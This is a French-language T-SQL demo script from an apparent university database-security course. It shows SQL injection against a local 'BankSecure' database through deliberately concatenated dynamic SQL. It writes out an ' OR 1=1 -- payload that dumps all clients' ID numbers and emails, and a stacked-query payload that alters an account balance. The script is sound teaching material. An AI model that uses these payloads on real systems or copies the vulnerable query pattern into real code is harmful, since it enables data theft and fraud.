-- =====================================================================
-- Projet SBD : Securite des bases de donnees transactionnelles
-- Groupe 7 | Professeur : Ali KARTIT
-- Script 02 : Demo 3 - SQL Injection : ATTAQUE
--
-- Responsable : Membre 2
-- Ordre d'execution : 00_creation_BankSecure.sql PUIS ce script.
--
-- Objectif : montrer qu'une requete construite par concatenation
-- des entrees utilisateur peut etre detournee, avec un impact sur
-- la CONFIDENTIALITE (lecture de donnees non autorisees) et sur
-- l'INTEGRITE (modification de donnees non autorisee).
--
-- Dans une vraie application, ces entrees viennent d'un formulaire
-- (web ou desktop). Cette demo simule la couche application
-- directement en T-SQL pour se concentrer sur la base de donnees,
-- ou se trouvent la vulnerabilite et la protection reelles.
-- =====================================================================

USE BankSecure;
GO

-- ---------------------------------------------------------------------
-- PARTIE 1 : IMPACT SUR LA CONFIDENTIALITE
-- ---------------------------------------------------------------------

-- TEST 1 : entree normale d'un utilisateur
-- Simule un formulaire de connexion : email + CIN du client.
PRINT N'=== TEST 1 : recherche normale ===';

DECLARE @email NVARCHAR(150) = N'yassine.elamrani@example.com';
DECLARE @cin   NVARCHAR(20)  = N'AB123456';

-- PROBLEME : construction de la requete par concatenation directe
-- des entrees utilisateur (SQL dynamique non parametre).
DECLARE @sql NVARCHAR(MAX);
SET @sql =
    N'SELECT id, nom, CIN, email FROM dbo.Clients
      WHERE email = N''' + @email + N''' AND CIN = N''' + @cin + N''';';

PRINT N'Requete generee :';
PRINT @sql;

EXEC (@sql);

IF @@ROWCOUNT = 1
    PRINT N'>>> ACCES AUTORISE : 1 client trouve (comportement normal)';
ELSE
    PRINT N'>>> ACCES REFUSE : aucun resultat';
GO

-- TEST 2 : entree malveillante (payload : ' OR 1=1 --)
PRINT N'=== TEST 2 : tentative d''injection (confidentialite) ===';

DECLARE @email_attaquant NVARCHAR(150) = N''' OR 1=1 --';
DECLARE @cin_attaquant   NVARCHAR(20)  = N'peu importe';

DECLARE @sql_attaque NVARCHAR(MAX);
SET @sql_attaque =
    N'SELECT id, nom, CIN, email FROM dbo.Clients
      WHERE email = N''' + @email_attaquant +
      N''' AND CIN = N''' + @cin_attaquant + N''';';

PRINT N'Requete generee apres injection :';
PRINT @sql_attaque;
PRINT N'Explication : --  transforme le reste de la ligne en commentaire.';
PRINT N'La condition devient : WHERE email = '''' OR 1=1';
PRINT N'1=1 est toujours vrai : TOUS les clients sont retournes.';

EXEC (@sql_attaque);

PRINT N'>>> ACCES AUTORISE sur ' + CAST(@@ROWCOUNT AS NVARCHAR) +
      N' client(s) : fuite de confidentialite (CIN et email de tous les clients).';

SELECT N'Professeur : Ali KARTIT' AS Trace;
GO

-- ---------------------------------------------------------------------
-- PARTIE 2 : IMPACT SUR L'INTEGRITE
-- ---------------------------------------------------------------------
-- SQL Server execute plusieurs instructions separees par ";" dans un
-- meme lot (requete empilee / "stacked query"). Un attaquant peut donc
-- aussi MODIFIER des donnees, pas seulement les lire.
--
-- Avertissement : ce test modifie reellement le solde du compte 1.
-- Il est remis a sa valeur d'origine a la fin du script.

PRINT N'=== TEST 3 : tentative d''injection (integrite) ===';

SELECT id, solde AS solde_avant FROM dbo.Comptes WHERE id = 1;   -- attendu : 1000.00

DECLARE @email_integrite NVARCHAR(200) =
    N''' ; UPDATE dbo.Comptes SET solde = 999999 WHERE id = 1; --';
DECLARE @cin_integrite NVARCHAR(20) = N'peu importe';

DECLARE @sql_integrite NVARCHAR(MAX);
SET @sql_integrite =
    N'SELECT id, nom, CIN, email FROM dbo.Clients
      WHERE email = N''' + @email_integrite +
      N''' AND CIN = N''' + @cin_integrite + N''';';

PRINT N'Requete generee (deux instructions separees par ;) :';
PRINT @sql_integrite;

EXEC (@sql_integrite);

SELECT id, solde AS solde_apres FROM dbo.Comptes WHERE id = 1;  -- attendu : 999999.00

PRINT N'>>> Le solde du compte 1 a ete modifie SANS passer par usp_EffectuerVirement';
PRINT N'    et sans laisser de trace dans Virements : atteinte a l''integrite.';

-- Remise a zero immediate (demo locale uniquement)
UPDATE dbo.Comptes SET solde = 1000.00 WHERE id = 1;
SELECT id, solde AS solde_restaure FROM dbo.Comptes WHERE id = 1;  -- attendu : 1000.00

SELECT N'Professeur : Ali KARTIT' AS Trace;
GO